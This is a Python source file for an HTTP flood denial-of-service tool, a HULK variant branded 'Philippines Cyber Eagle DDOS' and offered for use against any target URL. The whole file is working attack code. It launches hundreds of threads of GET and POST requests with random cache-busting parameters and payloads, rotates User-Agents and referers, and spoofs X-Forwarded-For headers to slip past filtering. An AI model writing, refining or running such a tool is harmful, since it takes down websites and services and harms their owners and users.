#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
HULK Termux Edition — upgraded by Ghostbyte443
Usage: python ghost_hulk.py <url> [threads] [duration]
Ex:    python ghost_hulk.py http://target.com 500 60
"""
import sys, os, time, signal, socket, threading, random, datetime
import urllib.request, urllib.parse, urllib.error, http.cookiejar
from colorama import Fore, Style, init

init(autoreset=True)

# ---------- Couleurs ----------
C_BANNER = Fore.MAGENTA + Style.BRIGHT
C_OK     = Fore.GREEN
C_INFO   = Fore.CYAN
C_WARN   = Fore.YELLOW
C_ERR    = Fore.RED

BANNER = r"""
Philippines Cyber Eagle DDOS - 2027
MADE BY GHOSTBYTE443
"""

# ---------- User-Agents ----------
UA_POOL = [
    "Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/115.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2227.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Mobile/15E148 Safari/604.1",
]

REFERERS = [
    "https://www.google.com/",
    "https://www.bing.com/",
    "https://www.yahoo.com/",
    "https://yandex.com/",
    "https://duckduckgo.com/",
    "https://www.facebook.com/",
    "https://t.co/",
]

# ---------- Compteurs globaux ----------
hits    = 0
errors  = 0
running = True
lock    = threading.Lock()

# ---------- Payloads aléatoires ----------
def random_payload(length=64):
    return os.urandom(length).hex()

def random_headers():
    return {
        "User-Agent":      random.choice(UA_POOL),
        "Referer":         random.choice(REFERERS),
        "Accept":          "*/*",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate",
        "Connection":      "keep-alive",
        "Cache-Control":   "no-cache",
        "X-Forwarded-For": "%d.%d.%d.%d" % tuple(random.randint(1, 254) for _ in range(4)),
    }

# ---------- Worker HTTP ----------
def worker(url, method="GET"):
    global hits, errors, running
    sep = "&" if "?" in url else "?"
    while running:
        try:
            target = url
            if "?" not in url:
                target = url + sep + random_payload(20)
            data = None
            if method == "POST":
                data = random_payload(random.randint(32, 2048)).encode()
            req = urllib.request.Request(
                target,
                data=data,
                headers=random_headers(),
                method=method,
            )
            try:
                with urllib.request.urlopen(req, timeout=6) as r:
                    r.read(1024)
                with lock:
                    hits += 1
            except urllib.error.HTTPError:
                # Server responded (4xx/5xx) — still a real hit
                with lock:
                    hits += 1
        except Exception:
            with lock:
                errors += 1

# ---------- Stats ----------
def stats_loop(duration):
    global running
    start = time.time()
    while running and (duration == 0 or time.time() - start < duration):
        time.sleep(1)
        if not running:
            break
        with lock:
            h, e = hits, errors
        elapsed = time.time() - start
        rate = h / elapsed if elapsed else 0
        print(f"{C_INFO}[stat]{Style.RESET_ALL} hits={C_OK}{h}{Style.RESET_ALL} "
              f"errors={C_ERR}{e}{Style.RESET_ALL} "
              f"rate={C_WARN}{rate:.1f} req/s{Style.RESET_ALL} "
              f"t={elapsed:.0f}s", flush=True)
    running = False

# ---------- Main ----------
def main():
    global running
    print(C_BANNER + BANNER + Style.RESET_ALL)

    if len(sys.argv) < 2:
        print(f"{C_WARN}Usage:{Style.RESET_ALL} python {sys.argv[0]} <url> [threads=200] [duration=0]")
        sys.exit(1)

    url = sys.argv[1]
    if not url.startswith("http"):
        url = "http://" + url

    try:
        threads  = int(sys.argv[2]) if len(sys.argv) > 2 else 200
    except ValueError:
        print(f"{C_ERR}Invalid threads value{Style.RESET_ALL}")
        sys.exit(1)

    try:
        duration = int(sys.argv[3]) if len(sys.argv) > 3 else 0
    except ValueError:
        print(f"{C_ERR}Invalid duration value{Style.RESET_ALL}")
        sys.exit(1)

    # Validate URL
    parsed = urllib.parse.urlparse(url)
    if not parsed.scheme or not parsed.netloc:
        print(f"{C_ERR}Invalid URL: {url}{Style.RESET_ALL}")
        sys.exit(1)

    print(f"{C_INFO}Target  :{Style.RESET_ALL} {url}")
    print(f"{C_INFO}Threads :{Style.RESET_ALL} {threads}")
    print(f"{C_INFO}Duration:{Style.RESET_ALL} {'infinite' if duration == 0 else str(duration)+'s'}")
    print(f"{C_WARN}CTRL+C to stop{Style.RESET_ALL}\n")

    # Stats thread (non-daemon so it can finish countdown on duration)
    stats_t = threading.Thread(target=stats_loop, args=(duration,), daemon=True)
    stats_t.start()

    # Workers
    for i in range(threads):
        method = "GET" if i % 3 else "POST"
        t = threading.Thread(target=worker, args=(url, method), daemon=True)
        t.start()

    try:
        while running:
            time.sleep(0.5)
    except KeyboardInterrupt:
        running = False
        print(f"\n{C_WARN}[!] Stopped by user.{Style.RESET_ALL}")

    # Give workers a moment to wind down
    time.sleep(0.3)

    with lock:
        h, e = hits, errors
    print(f"\n{C_OK}Total hits  : {h}{Style.RESET_ALL}")
    print(f"{C_ERR}Total errors: {e}{Style.RESET_ALL}")


if __name__ == "__main__":
    main()
